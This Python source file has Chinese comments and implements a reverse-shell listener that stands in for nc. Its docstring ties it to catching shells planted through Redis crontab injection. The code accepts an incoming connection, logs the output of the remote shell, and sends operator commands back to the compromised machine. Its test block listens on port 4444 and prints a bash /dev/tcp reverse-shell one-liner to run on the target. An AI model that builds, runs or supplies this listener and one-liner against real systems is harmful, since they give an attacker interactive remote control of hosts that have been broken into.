#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
反弹Shell监听器 - 替代nc命令
用于接收Redis Crontab反弹Shell
"""

import socket
import threading
import time
from typing import Optional, Callable
import asyncio


class ReverseShellListener:
    """反弹Shell监听器"""
    
    def __init__(self, port: int, callback: Optional[Callable] = None):
        self.port = port
        self.callback = callback
        self.server_socket = None
        self.client_socket = None
        self.is_running = False
        self.thread = None
        self.output_buffer = []
        
    def start(self):
        """启动监听器"""
        if self.is_running:
            return False
        
        try:
            self.server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.server_socket.bind(('0.0.0.0', self.port))
            self.server_socket.listen(1)
            self.server_socket.settimeout(1.0)  # 1秒超时，用于检查停止信号
            
            self.is_running = True
            self.thread = threading.Thread(target=self._listen_loop, daemon=True)
            self.thread.start()
            
            return True
        except Exception as e:
            print(f"启动监听器失败: {e}")
            return False
    
    def stop(self):
        """停止监听器"""
        self.is_running = False
        
        if self.client_socket:
            try:
                self.client_socket.close()
            except:
                pass
        
        if self.server_socket:
            try:
                self.server_socket.close()
            except:
                pass
        
        if self.thread:
            self.thread.join(timeout=2)
    
    def _listen_loop(self):
        """监听循环"""
        self._log(f"🎧 监听器已启动，等待连接... (端口 {self.port})")
        
        while self.is_running:
            try:
                # 等待连接（带超时）
                self.client_socket, addr = self.server_socket.accept()
                self._log(f"✅ 收到连接: {addr[0]}:{addr[1]}")
                
                # 处理连接
                self._handle_connection()
                
            except socket.timeout:
                # 超时，继续循环检查is_running
                continue
            except Exception as e:
                if self.is_running:
                    self._log(f"❌ 监听错误: {e}")
                break
        
        self._log("🛑 监听器已停止")
    
    def _handle_connection(self):
        """处理客户端连接"""
        try:
            self.client_socket.settimeout(0.5)
            
            while self.is_running:
                try:
                    data = self.client_socket.recv(4096)
                    if not data:
                        break
                    
                    output = data.decode('utf-8', errors='ignore')
                    self._log(output, is_shell_output=True)
                    
                except socket.timeout:
                    continue
                except Exception as e:
                    self._log(f"接收数据错误: {e}")
                    break
            
        except Exception as e:
            self._log(f"处理连接错误: {e}")
        finally:
            if self.client_socket:
                try:
                    self.client_socket.close()
                except:
                    pass
            self._log("🔌 连接已断开")
    
    def send_command(self, command: str) -> bool:
        """发送命令到反弹Shell"""
        if not self.client_socket:
            return False
        
        try:
            self.client_socket.send((command + '\n').encode('utf-8'))
            return True
        except Exception as e:
            self._log(f"发送命令失败: {e}")
            return False
    
    def _log(self, message: str, is_shell_output: bool = False):
        """记录日志"""
        timestamp = time.strftime('%H:%M:%S')
        log_entry = {
            'timestamp': timestamp,
            'message': message,
            'is_shell_output': is_shell_output
        }
        self.output_buffer.append(log_entry)
        
        # 限制缓冲区大小
        if len(self.output_buffer) > 1000:
            self.output_buffer = self.output_buffer[-1000:]
        
        # 调用回调
        if self.callback:
            self.callback(log_entry)
    
    def get_output(self) -> list:
        """获取输出缓冲区"""
        return self.output_buffer.copy()
    
    def clear_output(self):
        """清空输出缓冲区"""
        self.output_buffer.clear()


# 全局监听器管理
_active_listeners = {}


def start_listener(port: int) -> dict:
    """启动监听器"""
    global _active_listeners
    
    # 检查端口是否已被使用
    if port in _active_listeners:
        listener = _active_listeners[port]
        if listener.is_running:
            return {
                'success': False,
                'error': f'端口 {port} 已在监听中'
            }
    
    # 创建并启动监听器
    listener = ReverseShellListener(port)
    if listener.start():
        _active_listeners[port] = listener
        return {
            'success': True,
            'port': port,
            'message': f'监听器已启动，等待连接... (端口 {port})'
        }
    else:
        return {
            'success': False,
            'error': f'启动监听器失败 (端口 {port})'
        }


def stop_listener(port: int) -> dict:
    """停止监听器"""
    global _active_listeners
    
    if port not in _active_listeners:
        return {
            'success': False,
            'error': f'端口 {port} 没有活动的监听器'
        }
    
    listener = _active_listeners[port]
    listener.stop()
    del _active_listeners[port]
    
    return {
        'success': True,
        'message': f'监听器已停止 (端口 {port})'
    }


def get_listener_output(port: int) -> dict:
    """获取监听器输出"""
    global _active_listeners
    
    if port not in _active_listeners:
        return {
            'success': False,
            'error': f'端口 {port} 没有活动的监听器'
        }
    
    listener = _active_listeners[port]
    return {
        'success': True,
        'output': listener.get_output(),
        'is_running': listener.is_running
    }


def send_command_to_listener(port: int, command: str) -> dict:
    """发送命令到监听器"""
    global _active_listeners
    
    if port not in _active_listeners:
        return {
            'success': False,
            'error': f'端口 {port} 没有活动的监听器'
        }
    
    listener = _active_listeners[port]
    if listener.send_command(command):
        return {
            'success': True,
            'message': '命令已发送'
        }
    else:
        return {
            'success': False,
            'error': '发送命令失败，可能没有连接'
        }


def list_active_listeners() -> dict:
    """列出所有活动的监听器"""
    global _active_listeners
    
    listeners = []
    for port, listener in _active_listeners.items():
        listeners.append({
            'port': port,
            'is_running': listener.is_running,
            'output_count': len(listener.output_buffer)
        })
    
    return {
        'success': True,
        'listeners': listeners
    }


# 测试代码
if __name__ == '__main__':
    print("测试反弹Shell监听器...")
    
    # 启动监听器
    result = start_listener(4444)
    print(f"启动结果: {result}")
    
    if result['success']:
        print("监听器已启动，等待连接...")
        print("你可以在目标机器上执行:")
        print("  bash -i >& /dev/tcp/YOUR_IP/4444 0>&1")
        print("\n按Ctrl+C停止...")
        
        try:
            while True:
                time.sleep(1)
                # 获取输出
                output = get_listener_output(4444)
                if output['success'] and output['output']:
                    for entry in output['output'][-5:]:  # 显示最后5条
                        print(f"[{entry['timestamp']}] {entry['message']}")
        except KeyboardInterrupt:
            print("\n停止监听器...")
            stop_listener(4444)
            print("已停止")
